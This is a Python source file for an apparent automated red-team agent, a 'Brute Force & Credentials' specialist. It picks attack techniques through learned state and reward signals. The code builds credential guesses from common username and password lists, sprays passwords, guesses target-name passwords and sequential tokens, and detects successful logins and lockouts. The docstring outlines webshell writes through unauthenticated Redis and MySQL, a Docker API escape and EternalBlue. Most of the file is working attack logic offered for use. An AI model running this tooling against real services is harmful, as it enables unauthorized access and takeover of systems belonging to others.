"""ARES - Brute Force & Service Exploit Specialist (Brute)
=============================================
This specialist handles two types of attacks:
1. CREDENTIAL ATTACKS: Brute force passwords on SSH, FTP, HTTP, SMB
2. SERVICE EXPLOITS: Exploit misconfigured services (Redis, MySQL, Docker)

CREDENTIAL ATTACKS:
  Try common username/password combinations against login services.
  Techniques include:
  - Dictionary attack: Try top 1000 passwords for 'admin'
  - Password spray: Try 'Password1' across many usernames
  - Credential stuffing: Use leaked credentials from breaches
  - Pattern attack: Try target-specific passwords (company123, etc.)

SERVICE EXPLOITS:
  Many services are deployed with insecure defaults:
  - Redis (port 6379): Often no authentication. Can write PHP webshells
    via CONFIG SET dir + CONFIG SET dbfilename + SET key "<?php...>"
  - MySQL (port 3306): Default root with no password. Write webshell
    via SELECT '<?php...' INTO OUTFILE '/var/www/html/shell.php'
  - FTP (port 21): Anonymous write access to web root. Upload webshell.
  - Docker (port 2375): Unauthenticated API. Mount host filesystem.
  - MongoDB (port 27017): No auth by default. Read/write all data.
  - Elasticsearch (port 9200): No auth. Groovy sandbox escape for RCE.
  - SMB (port 445): EternalBlue (CVE-2017-0144) for unauthenticated RCE.

STATE SPACE (4 dimensions, ~80 states):
  1. target_service: ssh/ftp/http/smb/redis/mysql/unk
  2. rate_limited:   unk/yes/no
  3. creds_found:    yes/no (have we found valid credentials?)
  4. last_response:  auth/partial/locked/nul

ACTION SPACE (17 techniques):
  Brute force: SSH, FTP, HTTP form, HTTP basic, SMB, RDP, password spray
  Service:     Redis unauth, Redis Lua escape, FTP anonymous, MySQL default,
               MySQL UDF, PostgreSQL COPY, Docker escape, SMB EternalBlue
"""

from __future__ import annotations

from agents.red_team.specialist_base import (
    SpecialistAgent, AttackContext, SpecialistResult, Payload
)
from engine.exploit_taxonomy import get_all_payloads


class BruteSpecialist(SpecialistAgent):
    SPECIALIST_ID = 'brute'
    SPECIALIST_NAME = 'Brute Force & Credentials'
    ATTACK_CLASS = 'brute_force'

    AVAILABLE_ACTIONS = [
        'ssh_brute', 'ftp_brute', 'http_form_brute', 'smb_brute',
        'credential_spray', 'token_prediction',
        'password_pattern', 'hash_crack_offline',
        # Extended — service exploits from taxonomy
        'ftp_anonymous', 'http_basic_brute',
        'redis_unauth', 'redis_lua_escape',
        'mysql_default', 'mysql_udf',
        'postgres_copy',
        'docker_escape', 'smb_eternalblue',
    ]

    SEED_PAYLOADS = [
        'admin:admin', 'root:root', 'admin:password',
        'admin:123456', 'root:toor', 'ftp:ftp',
    ]

    COMMON_PASSWORDS = [
        'admin', 'password', '123456', 'root', 'toor', 'letmein',
        'changeme', 'welcome', 'monkey', 'dragon', 'master', 'qwerty',
        'login', 'abc123', 'passw0rd', 'admin123', 'Password1',
        'iloveyou', 'trustno1', 'sunshine', 'princess', 'football',
    ]

    COMMON_USERS = [
        'admin', 'root', 'administrator', 'user', 'test', 'guest',
        'ftp', 'www', 'mysql', 'postgres', 'oracle', 'tomcat',
        'deploy', 'jenkins', 'git', 'svn', 'backup', 'service',
    ]

    def get_specialist_state_key(self, ctx: AttackContext) -> str:
        service = self.specialty_knowledge.get('target_service', 'unk')
        rate_limit = self.specialty_knowledge.get('rate_limited', 'unk')
        creds_found = 'yes' if self.specialty_knowledge.get('valid_creds') else 'no'
        resp = self._last_response_type()
        return f's{service}_rl{rate_limit}_cf{creds_found}_r{resp}'

    def _last_response_type(self) -> str:
        if not self.attack_history:
            return 'unk'
        last = self.attack_history[-1]
        if last.fitness_score >= 0.9: return 'auth'
        if last.fitness_score >= 0.5: return 'partial'
        if last.fitness_score >= 0.2: return 'locked'
        return 'nul'

    def select_technique(self, state_key: str) -> str:
        return self.select_action_type(self.AVAILABLE_ACTIONS, state_key=state_key)

    def build_payload(self, technique: str, ctx: AttackContext) -> Payload:
        attempt_num = len(self.attack_history)

        if technique in ('ssh_brute', 'ftp_brute', 'smb_brute'):
            user_idx = attempt_num % len(self.COMMON_USERS)
            pass_idx = (attempt_num // len(self.COMMON_USERS)) % len(self.COMMON_PASSWORDS)
            user = self.COMMON_USERS[user_idx]
            pwd = self.COMMON_PASSWORDS[pass_idx]
            raw = f'{user}:{pwd}'

        elif technique == 'http_form_brute':
            pass_idx = attempt_num % len(self.COMMON_PASSWORDS)
            user = self.specialty_knowledge.get('target_user', 'admin')
            raw = f'{user}:{self.COMMON_PASSWORDS[pass_idx]}'

        elif technique == 'credential_spray':
            # One password, many users
            pwd = self.COMMON_PASSWORDS[attempt_num // len(self.COMMON_USERS) % len(self.COMMON_PASSWORDS)]
            user = self.COMMON_USERS[attempt_num % len(self.COMMON_USERS)]
            raw = f'{user}:{pwd}'

        elif technique == 'token_prediction':
            # Generate sequential token guesses
            raw = f'token_{attempt_num:06d}'

        elif technique == 'password_pattern':
            # Company/target-specific patterns
            target = ctx.target.split('.')[0] if '.' in ctx.target else ctx.target
            patterns = [
                f'{target}123', f'{target}!', f'{target}2024',
                f'{target}@123', f'P@ss{target}', f'{target}Admin',
            ]
            raw = f'admin:{patterns[attempt_num % len(patterns)]}'

        elif technique == 'hash_crack_offline':
            hashes = self.specialty_knowledge.get('captured_hashes', [])
            raw = hashes[0] if hashes else 'no_hashes_available'

        else:
            raw = f'admin:{self.COMMON_PASSWORDS[attempt_num % len(self.COMMON_PASSWORDS)]}'

        evolved = self._get_evolved_variant(technique)
        if evolved and evolved.fitness > 0.7:
            raw = evolved.raw

        service = 'ssh' if 'ssh' in technique else 'ftp' if 'ftp' in technique else 'http'
        return Payload(
            type='brute', technique=technique, raw=raw,
            target=ctx.target, param_name=service,
        )

    def interpret_response(self, response: dict) -> SpecialistResult:
        body = response.get('body', '')
        status = response.get('status', 0)
        result = SpecialistResult()

        # Successful authentication
        if any(w in body.lower() for w in ['authenticated', 'welcome', 'logged in',
                                             'success', 'shell', 'session opened']):
            result.success = True
            result.fitness_score = 1.0
            result.reward = 10.0
            # Extract working creds
            payload = response.get('payload', '')
            if ':' in payload:
                result.learned_facts['valid_creds'] = payload
            return result

        # SSH/FTP banner (service is alive)
        if any(w in body for w in ['SSH-', 'FTP', '220 ', '230 ']):
            result.fitness_score = 0.3
            result.reward = 0.5
            if 'SSH' in body:
                result.learned_facts['target_service'] = 'ssh'
            elif 'FTP' in body or '220' in body:
                result.learned_facts['target_service'] = 'ftp'
            return result

        # Rate limited / account locked
        if any(w in body.lower() for w in ['rate limit', 'too many', 'locked', 'blocked',
                                             'captcha', 'wait']):
            result.fitness_score = 0.15
            result.reward = -2.0
            result.learned_facts['rate_limited'] = True
            return result

        # Auth failed but service responded
        if any(w in body.lower() for w in ['invalid', 'incorrect', 'denied', 'failed',
                                             'wrong password', 'authentication failure']):
            result.fitness_score = 0.1
            result.reward = -0.5
            return result

        if result.fitness_score == 0:
            result.reward = -1.0

        return result
